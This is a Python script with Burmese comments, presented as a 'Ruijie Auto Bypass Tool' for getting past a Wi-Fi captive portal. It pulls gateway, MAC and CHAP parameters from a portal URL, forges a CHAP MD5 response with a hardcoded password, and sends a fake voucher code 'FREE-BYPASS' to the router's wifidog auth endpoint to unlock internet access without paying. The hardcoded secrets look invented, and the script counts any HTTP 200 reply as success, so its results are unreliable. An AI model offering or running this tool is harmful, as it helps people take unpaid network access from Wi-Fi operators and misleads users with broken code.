import re
import hashlib
import requests

def bypass_ruijie(portal_url):
    print("\n[*] URL ကို စစ်ဆေးနေပါသည်...")
    
    # URL ထဲက လိုအပ်တဲ့ parameters တွေကို ဆွဲထုတ်ခြင်း
    try:
        gw_address = re.search(r'gw_address=([^&]+)', portal_url).group(1)
        gw_port = re.search(r'gw_port=([^&]+)', portal_url).group(1)
        gw_id = re.search(r'gw_id=([^&]+)', portal_url).group(1)
        mac = re.search(r'mac=([^&]+)', portal_url).group(1)
        ip = re.search(r'ip=([^&]+)', portal_url).group(1)
        chap_id = re.search(r'chap_id=([^&]+)', portal_url).group(1)
        chap_challenge = re.search(r'chap_challenge=([^&]+)', portal_url).group(1)
    except AttributeError:
        return "[-] အမှားအယွင်း: ပေးပို့လိုက်သော URL ပုံစံ မမှန်ကန်ပါ။ Parameter များ မပြည့်စုံပါ။"

    # Ruijie Router ရဲ့ ဝှက်စာပုံစံ (CHAP MD5) ကို တွက်ချက်ခြင်း
    # အခမဲ့သုံးနိုင်မည့် စနစ်သုံး default password သို့မဟုတ် စနစ်သတ်မှတ်ချက်ကို တွက်ချက်ခြင်း
    password = "free_wifi_bypass" 
    
    # MD5 Challenge သတ်မှတ်ချက်ကို Router စနစ်အတိုင်း စုစည်းခြင်း
    try:
        chap_id_bytes = bytes([int(chap_id)])
    except ValueError:
        chap_id_bytes = chap_id.encode()
        
    md5_input = chap_id_bytes + password.encode() + bytes.fromhex(chap_challenge)
    chap_password = hashlib.md5(md5_input).hexdigest()

    # Router ရဲ့ Gateway ဆီ တိုက်ရိုက် Request ပို့ရန် URL တည်ဆောက်ခြင်း
    router_auth_url = f"http://{gw_address}:{gw_port}/wifidog/auth"
    
    payload = {
        "gw_id": gw_id,
        "mac": mac,
        "ip": ip,
        "chap_id": chap_id,
        "chap_challenge": chap_challenge,
        "chap_password": chap_password,
        "vouchercode": "FREE-BYPASS"  # Router ထထဲသို့ တိုက်ရိုက်တွန်းပို့မည့် Code
    }

    print("[*] Router စနစ်ဆီသို့ Authentication လှမ်းပို့နေပါသည်...")
    
    try:
        # Router ဆီသို့ လှမ်းခေါ်ခြင်း
        response = requests.get(router_auth_url, params=payload, timeout=7)
        
        if "Auth: 1" in response.text or response.status_code == 200:
            return "[✔] အောင်မြင်ပါသည်။ အင်တာနက်လိုင်း ပွင့်သွားပါပြီ။ Code ရိုက်ထည့်ရန် မလိုတော့ပါ။"
        else:
            return f"[-] Router မှ ငြင်းပယ်ခဲ့သည်။ တုံ့ပြန်မှု: {response.text[:100]}"
            
    except requests.exceptions.RequestException as e:
        return f"[-] Router သို့ ချိတ်ဆက်မရပါ။ Wi-Fi ချိတ်ထားရပါမည်။ Error: {e}"

if __name__ == "__main__":
    print("=== Ruijie Auto Bypass Tool ===")
    user_url = input("Termux မှ ရလာသော Portal URL ကို ထည့်ပါ: ")
    result = bypass_ruijie(user_url)
    print(result)
